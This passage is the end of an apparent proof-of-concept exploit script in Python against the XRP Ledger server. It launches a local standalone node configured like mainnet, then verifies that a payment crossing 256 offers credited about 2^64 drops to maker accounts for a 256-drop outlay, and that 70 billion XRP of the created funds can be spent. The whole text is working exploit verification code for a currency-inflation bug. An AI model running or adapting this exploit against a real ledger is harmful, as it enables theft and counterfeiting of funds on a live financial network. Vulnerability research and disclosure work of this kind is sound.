    spend_submitted = submit(
        rpc,
        spend_sender["seed"],
        {
            "TransactionType": "Payment",
            "Account": spend_sender["account"],
            "Destination": spend_recipient["account"],
            "Amount": str(SPENDABILITY_DROPS),
            "Sequence": sequence(rpc, spend_sender["account"]),
        },
    )
    spend_tx_hash = spend_submitted.get("tx_json", {}).get("hash") or spend_submitted.get(
        "tx_hash"
    )
    if not spend_tx_hash:
        raise PocError("spendability submit response did not contain a transaction hash")
    close_ledger(rpc, "70-billion-XRP spendability payment")
    spend_validated = wait_for_tx(rpc, str(spend_tx_hash))
    SPENDABILITY_TX_PATH.write_text(
        json.dumps(spend_validated, indent=2, sort_keys=True) + "\n",
        encoding="utf-8",
    )
    spend_meta = metadata(spend_validated)
    spend_sender_after = balance(rpc, spend_sender["account"])
    spend_recipient_after = balance(rpc, spend_recipient["account"])
    spend_coins_after = total_coins(rpc)
    spend_sender_delta = spend_sender_after - spend_sender_before
    spend_recipient_delta = spend_recipient_after - spend_recipient_before

    checks = {
        "local_fee_and_reserve_settings_match_mainnet": local_fees == expected_fees,
        "local_feature_presets_match_mainnet": (
            len(snapshot["feature_names"]) == len(snapshot["amendment_ids"])
            and {amendment_id(name) for name in snapshot["feature_names"]}
            == set(snapshot["amendment_ids"])
        ),
        "EnforceInvariants_is_enabled_on_mainnet": (
            ENFORCE_INVARIANTS_ID in snapshot["amendment_ids"]
        ),
        "submit_result_is_tesSUCCESS": submitted.get("engine_result") == "tesSUCCESS",
        "transaction_is_validated": validated.get("validated") is True,
        "metadata_result_is_tesSUCCESS": metadata_result(meta) == "tesSUCCESS",
        "all_256_offers_deleted": offer_deletions == MAKER_COUNT,
        "destination_received_256_USD": destination_usd == Decimal(MAKER_COUNT),
        "every_maker_received_2pow56_plus_1_drops": all(
            delta == OFFER_DROPS for delta in maker_deltas.values()
        ),
        "maker_credit_total_is_2pow64_plus_256": (
            maker_total == (1 << 64) + SEND_MAX_DROPS
        ),
        "source_spent_only_256_drops_plus_fee": (
            source_delta == -(SEND_MAX_DROPS + FEE_DROPS)
        ),
        "affected_balances_increased_by_2pow64_minus_fee": (
            affected_delta == (1 << 64) - FEE_DROPS
        ),
        "ledger_total_coins_only_burned_fee": coins_before - coins_after == FEE_DROPS,
        "every_maker_remains_below_per_account_cap": all(
            amount < MAX_ACCOUNT_DROPS for amount in makers_after.values()
        ),
        "spendability_submit_result_is_tesSUCCESS": (
            spend_submitted.get("engine_result") == "tesSUCCESS"
        ),
        "spendability_transaction_is_validated": spend_validated.get("validated") is True,
        "spendability_metadata_result_is_tesSUCCESS": (
            metadata_result(spend_meta) == "tesSUCCESS"
        ),
        "maker_spent_70_billion_XRP_plus_fee": (
            spend_sender_delta == -(SPENDABILITY_DROPS + FEE_DROPS)
        ),
        "recipient_received_70_billion_XRP": spend_recipient_delta == SPENDABILITY_DROPS,
        "spendability_ledger_only_burned_fee": (
            spend_coins_after - spend_coins_before == -FEE_DROPS
        ),
    }
    failed = [name for name, passed in checks.items() if not passed]

    proof = {
        "exploit_proven": not failed,
        "checks": checks,
        "failed_checks": failed,
        "server_build_version": server_info.get("info", {}).get("build_version"),
        "mainnet_config_snapshot": snapshot,
        "local_fee_settings": local_fees,
        "transaction_hash": str(tx_hash),
        "transaction_result": submitted.get("engine_result"),
        "metadata_result": metadata_result(meta),
        "maker_count": MAKER_COUNT,
        "offer_input_drops_each": OFFER_DROPS,
        "sendmax_drops": SEND_MAX_DROPS,
        "fee_drops": FEE_DROPS,
        "maker_credit_total_drops": maker_total,
        "expected_maker_credit_total_drops": (1 << 64) + SEND_MAX_DROPS,
        "source_delta_drops": source_delta,
        "affected_xrp_delta_drops": affected_delta,
        "expected_affected_xrp_delta_drops": (1 << 64) - FEE_DROPS,
        "affected_xrp_delta_xrp": str(Decimal(affected_delta) / Decimal(1_000_000)),
        "ledger_total_coins_before": coins_before,
        "ledger_total_coins_after": coins_after,
        "ledger_total_coins_delta": coins_after - coins_before,
        "destination_usd_balance": str(destination_usd),
        "deleted_offer_count": offer_deletions,
        "source_account": source["account"],
        "destination_account": destination["account"],
        "issuer_account": issuer["account"],
        "maker_accounts": [maker["account"] for maker in makers],
        "maker_balances_before": makers_before,
        "maker_balances_after": makers_after,
        "spendability_proven": all(
            checks[name]
            for name in (
                "spendability_submit_result_is_tesSUCCESS",
                "spendability_transaction_is_validated",
                "spendability_metadata_result_is_tesSUCCESS",
                "maker_spent_70_billion_XRP_plus_fee",
                "recipient_received_70_billion_XRP",
                "spendability_ledger_only_burned_fee",
            )
        ),
        "spendability_transaction_hash": str(spend_tx_hash),
        "spendability_transaction_result": metadata_result(spend_meta),
        "spendability_amount_drops": SPENDABILITY_DROPS,
        "spendability_amount_xrp": str(
            Decimal(SPENDABILITY_DROPS) / Decimal(1_000_000)
        ),
        "spendability_sender_account": spend_sender["account"],
        "spendability_recipient_account": spend_recipient["account"],
        "spendability_sender_delta_drops": spend_sender_delta,
        "spendability_recipient_delta_drops": spend_recipient_delta,
        "spendability_ledger_total_coins_delta": spend_coins_after - spend_coins_before,
    }
    PROOF_PATH.write_text(
        json.dumps(proof, indent=2, sort_keys=True) + "\n",
        encoding="utf-8",
    )

    summary = {
        key: proof[key]
        for key in (
            "exploit_proven",
            "transaction_hash",
            "transaction_result",
            "metadata_result",
            "maker_credit_total_drops",
            "source_delta_drops",
            "affected_xrp_delta_drops",
            "affected_xrp_delta_xrp",
            "ledger_total_coins_delta",
            "destination_usd_balance",
            "deleted_offer_count",
            "spendability_proven",
            "spendability_transaction_hash",
            "spendability_transaction_result",
            "spendability_amount_xrp",
            "spendability_sender_delta_drops",
            "spendability_recipient_delta_drops",
        )
    }
    print(json.dumps(summary, indent=2))
    print(f"proof: {PROOF_PATH}")

    if failed:
        raise PocError(f"proof checks failed: {failed}")
    return proof


def main() -> int:
    if not XRPLD_PATH.is_file():
        raise PocError(f"xrpld binary does not exist: {XRPLD_PATH}")
    if WORK_DIR.exists():
        raise PocError(f"work directory already exists: {WORK_DIR}")

    snapshot = load_snapshot(SNAPSHOT_PATH)
    WORK_DIR.mkdir(parents=True)
    MAINNET_CONFIG_PATH.write_text(
        json.dumps(snapshot, indent=2, sort_keys=True) + "\n",
        encoding="utf-8",
    )

    write_config(snapshot)
    stdout = SERVER_LOG_PATH.open("wb")
    process = subprocess.Popen(
        [str(XRPLD_PATH), "--conf", str(CONFIG_PATH), "--standalone"],
        cwd=WORK_DIR,
        stdout=stdout,
        stderr=subprocess.STDOUT,
        start_new_session=True,
    )
    rpc = Rpc()

    try:
        info = wait_until_ready(rpc, process)
        version = info.get("info", {}).get("build_version")
        if version != REQUIRED_VERSION:
            raise PocError(f"xrpld version is {version!r}, expected {REQUIRED_VERSION!r}")
        print(f"standalone xrpld {version} ready on {RPC_HOST}:{RPC_PORT}")
        run_challenge(rpc, info, snapshot)
        return 0
    finally:
        if process.poll() is None:
            try:
                rpc.call("stop")
                process.wait(timeout=15)
            except Exception:
                if process.poll() is None:
                    os.killpg(process.pid, signal.SIGTERM)
                    try:
                        process.wait(timeout=10)
                    except subprocess.TimeoutExpired:
                        os.killpg(process.pid, signal.SIGKILL)
                        process.wait(timeout=10)
        stdout.close()


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except (PocError, KeyError, TypeError, ValueError) as error:
        print(f"PoC failed: {error}", file=sys.stderr)
        raise SystemExit(1)
